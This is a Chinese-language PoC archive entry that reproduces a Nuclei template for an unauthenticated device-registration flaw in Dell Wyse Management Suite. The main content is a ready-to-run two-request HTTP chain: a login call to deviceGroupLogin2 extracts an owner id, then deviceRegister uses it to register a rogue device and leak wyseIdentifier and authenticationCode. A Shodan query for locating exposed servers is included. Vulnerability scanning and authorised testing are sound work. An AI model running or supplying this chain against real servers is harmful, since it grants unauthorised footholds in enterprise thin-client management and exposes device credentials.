---
title: 'wyse-devicegroup-register: Dell Wyse Management Suite - Unauthenticated Device Registration'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Dell Wyse Management Suite
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/wyse-devicegroup-register.yaml
biupoc_url: https://poc.biu.life/ti/BE2bBNkvkmAXk1rn64Xau8lJgc6CZKIHcGfwebPmsSWd2JuHny371aKsxfk9kcL7kG7GyPrDQ0sPG963SKBEKuGUSnUyyhc00sdGK8_iCJyEdvHEqTeabE7YKaYR5fbnuMLvr4uSLk0
references:
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/23443721484
- https://swarm.ptsecurity.com/business-logic-and-chains-unauthenticated-rce-in-dell-wyse-management-suite/
- https://pentest-tools.com/vulnerabilities-exploits/dell-wyse-management-suite-unauthenticated-device-registration_29053
- https://cve.imfht.com/poc_detail/876c20662aa443bed1dca2a2d5777f4b6d0babe6
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.1
- https://www.dell.com/support/manuals/en-us/wyse-wms/wyse-wms_3.0_ag/methods-to-register-devices-to-wyse-management-suite
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/23452967834
- https://s4e.io/tools/dell-wyse-management-suite-unauthenticated-device-registration-scanner
---

# wyse-devicegroup-register: Dell Wyse Management Suite - Unauthenticated Device Registration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BE2bBNkvkmAXk1rn64Xau8lJgc6CZKIHcGfwebPmsSWd2JuHny371aKsxfk9kcL7kG7GyPrDQ0sPG963SKBEKuGUSnUyyhc00sdGK8_iCJyEdvHEqTeabE7YKaYR5fbnuMLvr4uSLk0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dell Wyse Management Suite
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Dell Wyse Management Suite allows unauthenticated device registration by chaining deviceGroupLogin2 and deviceRegister endpoints, leaking wyseIdentifier and authenticationCode.

## PoC

```yaml
id: wyse-devicegroup-register

info:
  name: Dell Wyse Management Suite - Unauthenticated Device Registration
  author: DhiyaneshDK
  severity: high
  description: |
    Dell Wyse Management Suite allows unauthenticated device registration by chaining deviceGroupLogin2 and deviceRegister endpoints, leaking wyseIdentifier and authenticationCode.
  reference:
    - https://swarm.ptsecurity.com/business-logic-and-chains-unauthenticated-rce-in-dell-wyse-management-suite/
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"/ccm-web/"
  tags: dell,wyse,auth-bypass,misconfig

flow: http(1) && http (2)

http:
  - raw:
      - |
        POST /ccm-web/open/deviceGroupLogin2 HTTP/1.1
        Host: {{Hostname}}
        User-Agent: RMA
        Content-Type: application/json; charset=UTF-8

        {}

    extractors:
      - type: regex
        name: owner_id
        part: body
        group: 1
        regex:
          - '"id":([0-9]+)'
        internal: true

    matchers:
      - type: word
        part: body
        words:
          - '"isActive":true'
        internal: true

  - raw:
      - |
        POST /ccm-web/open/deviceRegister HTTP/1.1
        Host: {{Hostname}}
        User-Agent: RMA
        Content-Type: application/json; charset=UTF-8
        X-Stratus-device-owner-id: {{owner_id}}

        {"deviceType":{"type":81},"owner":{"id":{{owner_id}}},"macAddress":"ff:ff:ff:ff:ff:ff"}

    matchers:
      - type: word
        part: body
        words:
          - '"authenticationCode":'
          - '"wyseIdentifier"'
        condition: and
# digest: 4a0a004730450220214d7d8395e40b5ed5c3c1e65eaa82bb3e60c3527bd9abde483f68e3488c4d0a022100fda37b73af25eaa1a1edb3533fa88f07b0399a9319942050e7edbac5ec6e931d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wyse-devicegroup-register-dell-wyse-management-suite-unauthenticated-device-registration.yaml`](../../pocs/2026/2026_wyse-devicegroup-register-dell-wyse-management-suite-unauthenticated-device-registration.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/wyse-devicegroup-register.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/23443721484
- https://swarm.ptsecurity.com/business-logic-and-chains-unauthenticated-rce-in-dell-wyse-management-suite/
- https://pentest-tools.com/vulnerabilities-exploits/dell-wyse-management-suite-unauthenticated-device-registration_29053
- https://cve.imfht.com/poc_detail/876c20662aa443bed1dca2a2d5777f4b6d0babe6
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.1
- https://www.dell.com/support/manuals/en-us/wyse-wms/wyse-wms_3.0_ag/methods-to-register-devices-to-wyse-management-suite
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/23452967834
- https://s4e.io/tools/dell-wyse-management-suite-unauthenticated-device-registration-scanner
